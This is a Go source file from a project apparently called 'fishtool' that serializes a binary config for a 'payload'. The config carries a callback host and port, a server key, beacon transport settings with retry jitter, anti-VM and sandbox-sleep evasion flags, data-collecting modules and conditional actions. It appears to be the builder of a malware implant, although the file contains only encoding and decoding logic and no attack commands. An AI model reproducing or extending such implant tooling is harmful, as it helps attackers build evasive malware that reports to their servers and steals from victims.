package build

import (
	"bytes"
	"encoding/base64"
	"encoding/binary"
	"encoding/json"
	"fmt"
	"sort"
	"unicode/utf8"

	"fishtool/internal/payload/model"
)

// Deterministic TLV encoding of ConfigPayload (the AGCF payload bytes).
//
// Every node is tag(u8) | length(u32 BE) | value(length bytes). Map/struct
// containers are emitted with child tags in ascending order; ordered lists use
// repeated item tags (0x01) whose byte order preserves list order.
const (
	tagPayloadID       byte = 0x01
	tagTargetLabel     byte = 0x02
	tagExpiresAt       byte = 0x03
	tagEndpoint        byte = 0x10
	tagTransport       byte = 0x20
	tagRuntime         byte = 0x30
	tagModules         byte = 0x40
	tagActions         byte = 0x50
	maxTLVStringLength      = 16 << 10
	maxConditionDepth       = 16
)

const (
	endpointTagHost      byte = 0x01
	endpointTagPort      byte = 0x02
	endpointTagKeyID     byte = 0x03
	endpointTagServerPub byte = 0x04
)

const (
	transportTagMethod       byte = 0x01
	transportTagPath         byte = 0x02
	transportTagCodecID      byte = 0x03
	transportTagUserAgent    byte = 0x04
	transportTagHeaders      byte = 0x05
	transportTagResponse     byte = 0x06
	responseTagMaxRetries    byte = 0x01
	responseTagBaseBackoff   byte = 0x02
	responseTagMaxBackoff    byte = 0x03
	responseTagJitter        byte = 0x04
	headerEntryTag           byte = 0x01
	headerEntryKeyTag        byte = 0x01
	headerEntryValueTag      byte = 0x02
	runtimeTagAntiVM         byte = 0x01
	runtimeTagSandboxSleep   byte = 0x02
	runtimeTagWaitDesktop    byte = 0x03
	runtimeTagExecTimeout    byte = 0x04
	runtimeTagProgramVersion byte = 0x05
	runtimeTagClientVersion  byte = 0x06
	runtimeTagSourceMode     byte = 0x07
	moduleItemTag            byte = 0x01
	moduleTagID              byte = 0x01
	moduleTagType            byte = 0x02
	moduleTagFields          byte = 0x03
	moduleTagParams          byte = 0x04
	actionItemTag            byte = 0x01
	actionTagType            byte = 0x01
	actionTagOnError         byte = 0x02
	actionTagParams          byte = 0x03
	actionTagCondition       byte = 0x04
	condTagOp                byte = 0x01
	condTagLHS               byte = 0x02
	condTagRHS               byte = 0x03
	condTagCaseInsensitive   byte = 0x04
	condTagNodes             byte = 0x05
	lhsTagField              byte = 0x01
	lhsTagLiteral            byte = 0x02
	condItemTag              byte = 0x01
)

func codecIDFor(codec string) (byte, error) {
	switch codec {
	case "raw":
		return 1, nil
	case "json_b64":
		return 2, nil
	case "form_b64":
		return 3, nil
	default:
		return 0, fmt.Errorf("unsupported transport codec %q", codec)
	}
}

func codecForID(id byte) (string, error) {
	switch id {
	case 1:
		return "raw", nil
	case 2:
		return "json_b64", nil
	case 3:
		return "form_b64", nil
	default:
		return "", fmt.Errorf("unknown transport codec id %d", id)
	}
}

type tlvField struct {
	tag   byte
	value []byte
}

func encodeContainer(fields ...tlvField) []byte {
	sort.SliceStable(fields, func(i, j int) bool { return fields[i].tag < fields[j].tag })
	var out bytes.Buffer
	for _, f := range fields {
		out.WriteByte(f.tag)
		var lenBuf [4]byte
		binary.BigEndian.PutUint32(lenBuf[:], uint32(len(f.value)))
		out.Write(lenBuf[:])
		out.Write(f.value)
	}
	return out.Bytes()
}

func tlvString(tag byte, s string) (tlvField, error) {
	if !utf8.ValidString(s) {
		return tlvField{}, fmt.Errorf("TLV string is not valid UTF-8")
	}
	if len(s) > maxTLVStringLength {
		return tlvField{}, fmt.Errorf("TLV string exceeds %d bytes", maxTLVStringLength)
	}
	return tlvField{tag: tag, value: []byte(s)}, nil
}

func tlvBytes(tag byte, v []byte) tlvField { return tlvField{tag: tag, value: v} }

func tlvU8(tag byte, v byte) tlvField { return tlvField{tag: tag, value: []byte{v}} }

func tlvU16(tag byte, v int) tlvField {
	var b [2]byte
	binary.BigEndian.PutUint16(b[:], uint16(v))
	return tlvField{tag: tag, value: b[:]}
}

func tlvU32(tag byte, v uint32) tlvField {
	var b [4]byte
	binary.BigEndian.PutUint32(b[:], v)
	return tlvField{tag: tag, value: b[:]}
}

func tlvU64(tag byte, v uint64) tlvField {
	var b [8]byte
	binary.BigEndian.PutUint64(b[:], v)
	return tlvField{tag: tag, value: b[:]}
}

func tlvList(tag byte, items [][]byte) []byte {
	var out bytes.Buffer
	for _, item := range items {
		out.WriteByte(0x01)
		var lenBuf [4]byte
		binary.BigEndian.PutUint32(lenBuf[:], uint32(len(item)))
		out.Write(lenBuf[:])
		out.Write(item)
	}
	_ = tag
	return out.Bytes()
}

func canonicalJSONFor(v any) ([]byte, error) {
	if v == nil {
		return nil, nil
	}
	b, err := json.Marshal(v)
	if err != nil {
		return nil, err
	}
	// Round-trip through a generic value so object keys are sorted and
	// whitespace is canonical regardless of the input representation.
	var generic any
	dec := json.NewDecoder(bytes.NewReader(b))
	dec.UseNumber()
	if err := dec.Decode(&generic); err != nil {
		return nil, err
	}
	return json.Marshal(generic)
}

func canonicalRawFor(raw json.RawMessage) ([]byte, error) {
	if len(bytes.TrimSpace(raw)) == 0 || string(bytes.TrimSpace(raw)) == "null" {
		return []byte("{}"), nil
	}
	var v any
	dec := json.NewDecoder(bytes.NewReader(raw))
	dec.UseNumber()
	if err := dec.Decode(&v); err != nil {
		return nil, err
	}
	return json.Marshal(v)
}

// EncodeConfigTLV renders the deterministic TLV payload bytes (without the
// 16-byte AGCF header).
func EncodeConfigTLV(payload ConfigPayload) ([]byte, error) {
	pid, err := tlvString(tagPayloadID, payload.PayloadID)
	if err != nil {
		return nil, err
	}
	label, err := tlvString(tagTargetLabel, payload.TargetLabel)
	if err != nil {
		return nil, err
	}
	host, err := tlvString(endpointTagHost, payload.Endpoint.Host)
	if err != nil {
		return nil, err
	}
	keyID, err := tlvString(endpointTagKeyID, payload.Endpoint.KeyID)
	if err != nil {
		return nil, err
	}
	pub, err := decodeServerPubForTLV(payload.Endpoint.ServerPubB64)
	if err != nil {
		return nil, err
	}
	if payload.Endpoint.Port < 0 || payload.Endpoint.Port > 65535 {
		return nil, fmt.Errorf("endpoint port out of range")
	}
	endpoint := encodeContainer(
		host,
		tlvU16(endpointTagPort, payload.Endpoint.Port),
		keyID,
		tlvBytes(endpointTagServerPub, pub),
	)

	method, err := tlvString(transportTagMethod, payload.Transport.Method)
	if err != nil {
		return nil, err
	}
	path, err := tlvString(transportTagPath, payload.Transport.Path)
	if err != nil {
		return nil, err
	}
	ua, err := tlvString(transportTagUserAgent, payload.Transport.UserAgent)
	if err != nil {
		return nil, err
	}
	codecID, err := codecIDFor(payload.Transport.Codec)
	if err != nil {
		return nil, err
	}
	headerKeys := make([]string, 0, len(payload.Transport.Headers))
	for k := range payload.Transport.Headers {
		headerKeys = append(headerKeys, k)
	}
	sort.Strings(headerKeys)
	headerItems := make([][]byte, 0, len(headerKeys))
	for _, k := range headerKeys {
		hk, herr := tlvString(headerEntryKeyTag, k)
		if herr != nil {
			return nil, herr
		}
		hv, herr := tlvString(headerEntryValueTag, payload.Transport.Headers[k])
		if herr != nil {
			return nil, herr
		}
		headerItems = append(headerItems, encodeContainer(hk, hv))
	}
	headersContainer := tlvList(headerEntryTag, headerItems)
	rp := payload.Transport.Response
	response := encodeContainer(
		tlvU16(responseTagMaxRetries, rp.MaxRetries),
		tlvU32(responseTagBaseBackoff, uint32(maxInt(rp.BaseBackoffMs, 0))),
		tlvU32(responseTagMaxBackoff, uint32(maxInt(rp.MaxBackoffMs, 0))),
		tlvU8(responseTagJitter, boolByte(rp.Jitter)),
	)
	transport := encodeContainer(
		method,
		path,
		tlvU8(transportTagCodecID, codecID),
		ua,
		tlvBytes(transportTagHeaders, headersContainer),
		tlvBytes(transportTagResponse, response),
	)

	rt := payload.Program.Runtime
	runtimeC := encodeContainer(
		tlvU8(runtimeTagAntiVM, boolByte(rt.AntiVM)),
		tlvU32(runtimeTagSandboxSleep, uint32(maxInt(rt.SandboxSleepSec, 0))),
		tlvU8(runtimeTagWaitDesktop, boolByte(rt.WaitForDesktop)),
		tlvU32(runtimeTagExecTimeout, uint32(maxInt(rt.ExecutionTimeoutSec, 0))),
		tlvU32(runtimeTagProgramVersion, uint32(maxInt(payload.Program.Version, 0))),
		mustTLVString(runtimeTagClientVersion, payload.Program.ClientVersion),
		mustTLVString(runtimeTagSourceMode, payload.Program.SourceMode),
	)

	moduleItems := make([][]byte, 0, len(payload.Program.Modules))
	for _, m := range payload.Program.Modules {
		id, ierr := tlvString(moduleTagID, m.ID)
		if ierr != nil {
			return nil, ierr
		}
		typ, terr := tlvString(moduleTagType, m.Type)
		if terr != nil {
			return nil, terr
		}
		fieldItems := make([][]byte, 0, len(m.Fields))
		for _, key := range m.Fields {
			kf, kerr := tlvString(0x01, key)
			if kerr != nil {
				return nil, kerr
			}
			fieldItems = append(fieldItems, kf.value)
		}
		var fieldsBuf bytes.Buffer
		for _, fv := range fieldItems {
			fieldsBuf.WriteByte(0x01)
			var lenBuf [4]byte
			binary.BigEndian.PutUint32(lenBuf[:], uint32(len(fv)))
			fieldsBuf.Write(lenBuf[:])
			fieldsBuf.Write(fv)
		}
		params, perr := canonicalRawFor(m.Params)
		if perr != nil {
			return nil, fmt.Errorf("module %s params: %w", m.ID, perr)
		}
		item := encodeContainer(
			id, typ,
			tlvBytes(moduleTagFields, fieldsBuf.Bytes()),
			tlvBytes(moduleTagParams, params),
		)
		moduleItems = append(moduleItems, item)
	}
	modules := tlvList(tagModules, moduleItems)

	actionItems := make([][]byte, 0, len(payload.Program.Actions))
	for i := range payload.Program.Actions {
		a := &payload.Program.Actions[i]
		typ, terr := tlvString(actionTagType, a.Type)
		if terr != nil {
			return nil, terr
		}
		onErr := byte(1)
		if a.OnError == "continue" {
			onErr = 2
		}
		params, perr := canonicalRawFor(a.Params)
		if perr != nil {
			return nil, fmt.Errorf("action %d params: %w", i, perr)
		}
		fields := []tlvField{typ, tlvU8(actionTagOnError, onErr), tlvBytes(actionTagParams, params)}
		if a.When != nil {
			cond, cerr := encodeConditionTLV(a.When, 1)
			if cerr != nil {
				return nil, fmt.Errorf("action %d condition: %w", i, cerr)
			}
			fields = append(fields, tlvBytes(actionTagCondition, cond))
		}
		actionItems = append(actionItems, encodeContainer(fields...))
	}
	actions := tlvList(tagActions, actionItems)

	return encodeContainer(
		pid,
		label,
		tlvU64(tagExpiresAt, uint64(payload.ExpiresAt)),
		tlvBytes(tagEndpoint, endpoint),
		tlvBytes(tagTransport, transport),
		tlvBytes(tagRuntime, runtimeC),
		tlvBytes(tagModules, modules),
		tlvBytes(tagActions, actions),
	), nil
}

func mustTLVString(tag byte, s string) tlvField {
	f, err := tlvString(tag, s)
	if err != nil {
		// Program metadata is validated before encoded; fall back to a bounded
		// prefix so encoding remains infallible for internal fields.
		if len(s) > maxTLVStringLength {
			s = s[:maxTLVStringLength]
		}
		return tlvField{tag: tag, value: []byte(s)}
	}
	return f
}

func maxInt(v, min int) int {
	if v < min {
		return min
	}
	return v
}

func boolByte(b bool) byte {
	if b {
		return 1
	}
	return 0
}

func decodeServerPubForTLV(b64 string) ([]byte, error) {
	if b64 == "" {
		return nil, nil
	}
	raw, err := base64.RawURLEncoding.DecodeString(b64)
	if err != nil {
		raw, err = base64.StdEncoding.DecodeString(b64)
	}
	if err != nil {
		return nil, fmt.Errorf("decode endpoint server_pub_b64: %w", err)
	}
	if len(raw) != 65 && len(raw) != 0 {
		return nil, fmt.Errorf("endpoint server_pub must be 65 bytes, got %d", len(raw))
	}
	return raw, nil
}

func encodeConditionTLV(node *model.ConditionNode, depth int) ([]byte, error) {
	if node == nil {
		return nil, fmt.Errorf("nil condition")
	}
	if depth > maxConditionDepth {
		return nil, fmt.Errorf("condition depth exceeds %d", maxConditionDepth)
	}
	op, err := tlvString(condTagOp, node.Op)
	if err != nil {
		return nil, err
	}
	fields := []tlvField{op, tlvU8(condTagCaseInsensitive, boolByte(node.CaseInsensitive))}
	if node.LHS != nil {
		lhsFields := []tlvField{}
		if node.LHS.Field != "" {
			f, ferr := tlvString(lhsTagField, node.LHS.Field)
			if ferr != nil {
				return nil, ferr
			}
			lhsFields = append(lhsFields, f)
		}
		if node.LHS.Literal != nil {
			lit, lerr := canonicalJSONFor(node.LHS.Literal)
			if lerr != nil {
				return nil, lerr
			}
			lhsFields = append(lhsFields, tlvBytes(lhsTagLiteral, lit))
		}
		fields = append(fields, tlvBytes(condTagLHS, encodeContainer(lhsFields...)))
	}
	if node.RHS != nil {
		rhs, rerr := canonicalJSONFor(node.RHS)
		if rerr != nil {
			return nil, rerr
		}
		if rhs != nil {
			fields = append(fields, tlvBytes(condTagRHS, rhs))
		}
	}
	if len(node.Nodes) > 0 {
		items := make([][]byte, 0, len(node.Nodes))
		for i := range node.Nodes {
			child, cerr := encodeConditionTLV(&node.Nodes[i], depth+1)
			if cerr != nil {
				return nil, cerr
			}
			items = append(items, child)
		}
		fields = append(fields, tlvBytes(condTagNodes, tlvList(condItemTag, items)))
	}
	return encodeContainer(fields...), nil
}

type tlvNode struct {
	tag   byte
	value []byte
}

func parseTLVSequence(data []byte) ([]tlvNode, error) {
	var out []tlvNode
	for pos := 0; pos < len(data); {
		if pos+5 > len(data) {
			return nil, fmt.Errorf("truncated TLV header")
		}
		tag := data[pos]
		length := int(binary.BigEndian.Uint32(data[pos+1 : pos+5]))
		pos += 5
		if length < 0 || pos+length > len(data) {
			return nil, fmt.Errorf("TLV length %d exceeds buffer", length)
		}
		out = append(out, tlvNode{tag: tag, value: data[pos : pos+length]})
		pos += length
	}
	return out, nil
}

func findTLV(nodes []tlvNode, tag byte) ([]byte, bool) {
	for _, n := range nodes {
		if n.tag == tag {
			return n.value, true
		}
	}
	return nil, false
}

func findTLVAll(nodes []tlvNode, tag byte) [][]byte {
	var out [][]byte
	for _, n := range nodes {
		if n.tag == tag {
			out = append(out, n.value)
		}
	}
	return out
}

func decodeTLVString(v []byte) string { return string(v) }

func decodeTLVJSON(v []byte) (any, error) {
	if len(v) == 0 {
		return nil, nil
	}
	var out any
	dec := json.NewDecoder(bytes.NewReader(v))
	dec.UseNumber()
	if err := dec.Decode(&out); err != nil {
		return nil, err
	}
	return out, nil
}

// DecodeConfigTLV parses deterministic TLV payload bytes into ConfigPayload.
func DecodeConfigTLV(data []byte) (ConfigPayload, error) {
	var payload ConfigPayload
	top, err := parseTLVSequence(data)
	if err != nil {
		return payload, err
	}
	if v, ok := findTLV(top, tagPayloadID); ok {
		payload.PayloadID = decodeTLVString(v)
	} else {
		return payload, fmt.Errorf("missing payload_id")
	}
	if v, ok := findTLV(top, tagTargetLabel); ok {
		payload.TargetLabel = decodeTLVString(v)
	}
	if v, ok := findTLV(top, tagExpiresAt); ok {
		if len(v) != 8 {
			return payload, fmt.Errorf("invalid expires_at length %d", len(v))
		}
		payload.ExpiresAt = int64(binary.BigEndian.Uint64(v))
	}
	if v, ok := findTLV(top, tagEndpoint); ok {
		nodes, perr := parseTLVSequence(v)
		if perr != nil {
			return payload, fmt.Errorf("endpoint: %w", perr)
		}
		if f, ok := findTLV(nodes, endpointTagHost); ok {
			payload.Endpoint.Host = decodeTLVString(f)
		}
		if p, ok := findTLV(nodes, endpointTagPort); ok {
			if len(p) != 2 {
				return payload, fmt.Errorf("endpoint port length %d", len(p))
			}
			payload.Endpoint.Port = int(binary.BigEndian.Uint16(p))
		}
		if k, ok := findTLV(nodes, endpointTagKeyID); ok {
			payload.Endpoint.KeyID = decodeTLVString(k)
		}
		if pub, ok := findTLV(nodes, endpointTagServerPub); ok {
			if len(pub) != 65 {
				return payload, fmt.Errorf("endpoint server_pub length %d", len(pub))
			}
			payload.Endpoint.ServerPubB64 = base64.RawURLEncoding.EncodeToString(pub)
		}
	}
	if v, ok := findTLV(top, tagTransport); ok {
		nodes, perr := parseTLVSequence(v)
		if perr != nil {
			return payload, fmt.Errorf("transport: %w", perr)
		}
		if m, ok := findTLV(nodes, transportTagMethod); ok {
			payload.Transport.Method = decodeTLVString(m)
		}
		if p, ok := findTLV(nodes, transportTagPath); ok {
			payload.Transport.Path = decodeTLVString(p)
		}
		if u, ok := findTLV(nodes, transportTagUserAgent); ok {
			payload.Transport.UserAgent = decodeTLVString(u)
		}
		if c, ok := findTLV(nodes, transportTagCodecID); ok {
			if len(c) != 1 {
				return payload, fmt.Errorf("transport codec id length %d", len(c))
			}
			codec, cerr := codecForID(c[0])
			if cerr != nil {
				return payload, cerr
			}
			payload.Transport.Codec = codec
		}
		if h, ok := findTLV(nodes, transportTagHeaders); ok {
			entries, herr := parseTLVSequence(h)
			if herr != nil {
				return payload, fmt.Errorf("transport headers: %w", herr)
			}
			headers := map[string]string{}
			for _, entry := range entries {
				kv, kerr := parseTLVSequence(entry.value)
				if kerr != nil {
					return payload, fmt.Errorf("transport header entry: %w", kerr)
				}
				key, _ := findTLV(kv, headerEntryKeyTag)
				val, _ := findTLV(kv, headerEntryValueTag)
				headers[decodeTLVString(key)] = decodeTLVString(val)
			}
			if len(headers) > 0 {
				payload.Transport.Headers = headers
			}
		}
		if r, ok := findTLV(nodes, transportTagResponse); ok {
			rn, rerr := parseTLVSequence(r)
			if rerr != nil {
				return payload, fmt.Errorf("transport response: %w", rerr)
			}
			if x, ok := findTLV(rn, responseTagMaxRetries); ok && len(x) == 2 {
				payload.Transport.Response.MaxRetries = int(binary.BigEndian.Uint16(x))
			}
			if x, ok := findTLV(rn, responseTagBaseBackoff); ok && len(x) == 4 {
				payload.Transport.Response.BaseBackoffMs = int(binary.BigEndian.Uint32(x))
			}
			if x, ok := findTLV(rn, responseTagMaxBackoff); ok && len(x) == 4 {
				payload.Transport.Response.MaxBackoffMs = int(binary.BigEndian.Uint32(x))
			}
			if x, ok := findTLV(rn, responseTagJitter); ok && len(x) == 1 {
				payload.Transport.Response.Jitter = x[0] != 0
			}
		}
	}
	if v, ok := findTLV(top, tagRuntime); ok {
		nodes, perr := parseTLVSequence(v)
		if perr != nil {
			return payload, fmt.Errorf("runtime: %w", perr)
		}
		rt := &payload.Program.Runtime
		if x, ok := findTLV(nodes, runtimeTagAntiVM); ok && len(x) == 1 {
			rt.AntiVM = x[0] != 0
		}
		if x, ok := findTLV(nodes, runtimeTagSandboxSleep); ok && len(x) == 4 {
			rt.SandboxSleepSec = int(binary.BigEndian.Uint32(x))
		}
		if x, ok := findTLV(nodes, runtimeTagWaitDesktop); ok && len(x) == 1 {
			rt.WaitForDesktop = x[0] != 0
		}
		if x, ok := findTLV(nodes, runtimeTagExecTimeout); ok && len(x) == 4 {
			rt.ExecutionTimeoutSec = int(binary.BigEndian.Uint32(x))
		}
		if x, ok := findTLV(nodes, runtimeTagProgramVersion); ok && len(x) == 4 {
			payload.Program.Version = int(binary.BigEndian.Uint32(x))
		}
		if x, ok := findTLV(nodes, runtimeTagClientVersion); ok {
			payload.Program.ClientVersion = decodeTLVString(x)
		}
		if x, ok := findTLV(nodes, runtimeTagSourceMode); ok {
			payload.Program.SourceMode = decodeTLVString(x)
		}
	}
	if v, ok := findTLV(top, tagModules); ok {
		items, perr := parseTLVSequence(v)
		if perr != nil {
			return payload, fmt.Errorf("modules: %w", perr)
		}
		for _, item := range items {
			if item.tag != moduleItemTag {
				continue
			}
			nodes, nerr := parseTLVSequence(item.value)
			if nerr != nil {
				return payload, fmt.Errorf("module item: %w", nerr)
			}
			m := ProgramModule{}
			if x, ok := findTLV(nodes, moduleTagID); ok {
				m.ID = decodeTLVString(x)
			}
			if x, ok := findTLV(nodes, moduleTagType); ok {
				m.Type = decodeTLVString(x)
			}
			if x, ok := findTLV(nodes, moduleTagFields); ok {
				fnodes, ferr := parseTLVSequence(x)
				if ferr != nil {
					return payload, fmt.Errorf("module fields: %w", ferr)
				}
				for _, fn := range fnodes {
					m.Fields = append(m.Fields, decodeTLVString(fn.value))
				}
			}
			if x, ok := findTLV(nodes, moduleTagParams); ok {
				m.Params = json.RawMessage(append([]byte(nil), x...))
			}
			payload.Program.Modules = append(payload.Program.Modules, m)
		}
	}
	if v, ok := findTLV(top, tagActions); ok {
		items, perr := parseTLVSequence(v)
		if perr != nil {
			return payload, fmt.Errorf("actions: %w", perr)
		}
		for _, item := range items {
			if item.tag != actionItemTag {
				continue
			}
			nodes, nerr := parseTLVSequence(item.value)
			if nerr != nil {
				return payload, fmt.Errorf("action item: %w", nerr)
			}
			a := ProgramAction{OnError: "abort"}
			if x, ok := findTLV(nodes, actionTagType); ok {
				a.Type = decodeTLVString(x)
			}
			if x, ok := findTLV(nodes, actionTagOnError); ok && len(x) == 1 {
				if x[0] == 2 {
					a.OnError = "continue"
				}
			}
			if x, ok := findTLV(nodes, actionTagParams); ok {
				a.Params = json.RawMessage(append([]byte(nil), x...))
			}
			if x, ok := findTLV(nodes, actionTagCondition); ok {
				node, cerr := decodeConditionTLV(x, 1)
				if cerr != nil {
					return payload, fmt.Errorf("action condition: %w", cerr)
				}
				a.When = node
			}
			payload.Program.Actions = append(payload.Program.Actions, a)
		}
	}
	return payload, nil
}

func decodeConditionTLV(data []byte, depth int) (*model.ConditionNode, error) {
	if depth > maxConditionDepth {
		return nil, fmt.Errorf("condition depth exceeds %d", maxConditionDepth)
	}
	nodes, err := parseTLVSequence(data)
	if err != nil {
		return nil, err
	}
	out := &model.ConditionNode{}
	if x, ok := findTLV(nodes, condTagOp); ok {
		out.Op = decodeTLVString(x)
	}
	if x, ok := findTLV(nodes, condTagCaseInsensitive); ok && len(x) == 1 {
		out.CaseInsensitive = x[0] != 0
	}
	if x, ok := findTLV(nodes, condTagLHS); ok {
		ln, lerr := parseTLVSequence(x)
		if lerr != nil {
			return nil, lerr
		}
		lhs := &model.ValueRef{}
		if f, ok := findTLV(ln, lhsTagField); ok {
			lhs.Field = decodeTLVString(f)
		}
		if lit, ok := findTLV(ln, lhsTagLiteral); ok {
			v, verr := decodeTLVJSON(lit)
			if verr != nil {
				return nil, verr
			}
			lhs.Literal = v
		}
		out.LHS = lhs
	}
	if x, ok := findTLV(nodes, condTagRHS); ok {
		v, verr := decodeTLVJSON(x)
		if verr != nil {
			return nil, verr
		}
		out.RHS = v
	}
	if x, ok := findTLV(nodes, condTagNodes); ok {
		items, lerr := parseTLVSequence(x)
		if lerr != nil {
			return nil, lerr
		}
		for _, item := range items {
			n, nerr := decodeConditionTLV(item.value, depth+1)
			if nerr != nil {
				return nil, nerr
			}
			out.Nodes = append(out.Nodes, *n)
		}
	}
	return out, nil
}
